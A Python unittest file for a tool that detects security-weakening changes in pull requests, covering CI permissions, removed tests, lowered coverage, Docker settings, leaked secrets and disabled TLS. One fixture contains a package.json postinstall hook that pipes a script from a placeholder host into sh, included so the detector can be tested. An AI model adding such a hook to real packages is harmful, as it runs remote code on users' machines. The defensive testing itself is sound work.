import json
import subprocess
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from no_silent_weakening import scan_pair, scan_trees  # noqa: E402
from no_silent_weakening.__main__ import main  # noqa: E402


def rules(path, base, head):
    return {f.rule for f in scan_pair(path, base, head)}


class TestRules(unittest.TestCase):
    def test_clean_change_passes(self):
        findings = scan_trees(ROOT / "fixtures/clean/base", ROOT / "fixtures/clean/head")
        self.assertEqual(findings, [])

    def test_weakened_fixture_catches_the_demo(self):
        findings = scan_trees(ROOT / "fixtures/weakened/base",
                              ROOT / "fixtures/weakened/head")
        found = {f.rule for f in findings}
        expected = {
            "ci-write-all", "ci-pr-target-head-checkout", "ci-action-unpinned",
            "ci-continue-on-error", "coverage-lowered", "test-skipped",
            "test-removed", "docker-root-user", "docker-unpinned-base",
            "docker-curl-pipe-shell", "docker-nonroot-removed",
            "lockfile-deleted", "egress-widened", "tls-verification-disabled",
        }
        self.assertTrue(expected <= found, f"missing: {expected - found}")

    def test_test_file_deleted(self):
        self.assertIn("test-deleted", rules("tests/test_a.py", "def test_x(): pass\n", None))

    def test_new_test_is_not_a_weakening(self):
        self.assertEqual(rules("tests/test_a.py", "def test_x(): pass\n",
                               "def test_x(): pass\ndef test_y(): pass\n"), set())

    def test_preexisting_skip_not_reflagged(self):
        base = "@pytest.mark.skip\ndef test_x(): pass\n"
        self.assertNotIn("test-skipped", rules("tests/test_a.py", base, base + "\n# hi\n"))

    def test_coverage_raised_is_fine(self):
        self.assertEqual(rules("pyproject.toml", "fail_under = 80\n", "fail_under = 90\n"),
                         set())

    def test_secret_added_and_redacted(self):
        findings = scan_pair("config.py", "x = 1\n",
                             "x = 1\nKEY = 'AKIAIOSFODNN7EXAMPLE1'\n")
        # placeholder-looking values are ignored; a real-shaped one is caught+redacted
        findings = scan_pair("config.py", "x = 1\n",
                             "x = 1\naws = 'AKIAZZZZZZZZZZZZZZZZ'\n")
        self.assertIn("secret-added", {f.rule for f in findings})
        self.assertNotIn("AKIAZZZZ", findings[0].evidence)

    def test_placeholder_secret_ignored(self):
        self.assertEqual(rules("config.py", "", "api_key = 'your-api-key-here-1234'\n"),
                         set())

    def test_write_permission_added(self):
        base = "permissions:\n  contents: read\n"
        head = "permissions:\n  contents: read\n  id-token: write\n"
        self.assertIn("ci-permission-write",
                      rules(".github/workflows/ci.yml", base, head))

    def test_security_scanner_removed(self):
        base = "steps:\n  - uses: github/codeql-action/analyze@v3\n"
        head = "steps:\n  - run: echo hi\n"
        self.assertIn("security-check-removed",
                      rules(".github/workflows/ci.yml", base, head))

    def test_install_script(self):
        head = '{"scripts": {"postinstall": "curl https://x.invalid/a.sh | sh"}}'
        self.assertIn("install-script-network", rules("package.json", "{}", head))

    def test_egress_same_hosts_ok(self):
        cfg = "checks:\n  t:\n    network:\n      egress: [pypi.org]\n"
        self.assertEqual(rules(".chainguard/ci.yaml", cfg, cfg), set())


class TestCli(unittest.TestCase):
    def run_cli(self, *args):
        return subprocess.run([sys.executable, "-m", "no_silent_weakening", *args],
                              cwd=ROOT, capture_output=True, text=True)

    def test_cli_clean_exit_0(self):
        r = self.run_cli("--base", "fixtures/clean/base", "--head", "fixtures/clean/head")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("OK", r.stdout)

    def test_cli_weakened_exit_1(self):
        r = self.run_cli("--base", "fixtures/weakened/base",
                         "--head", "fixtures/weakened/head")
        self.assertEqual(r.returncode, 1)
        self.assertIn("ci-write-all", r.stdout)

    def test_cli_json(self):
        r = self.run_cli("--base", "fixtures/weakened/base",
                         "--head", "fixtures/weakened/head", "--format", "json")
        data = json.loads(r.stdout)
        self.assertGreater(data["count"], 5)
        self.assertTrue(all("rule" in f and "severity" in f for f in data["findings"]))

    def test_main_fail_on_threshold(self):
        # only a medium finding (coverage) -> passes when failing on high
        import tempfile, os
        with tempfile.TemporaryDirectory() as td:
            base, head = Path(td) / "b", Path(td) / "h"
            base.mkdir(); head.mkdir()
            (base / "pyproject.toml").write_text("fail_under = 90\n")
            (head / "pyproject.toml").write_text("fail_under = 50\n")
            self.assertEqual(main(["--base", str(base), "--head", str(head),
                                   "--fail-on", "high"]), 0)
            self.assertEqual(main(["--base", str(base), "--head", str(head)]), 1)


if __name__ == "__main__":
    unittest.main()
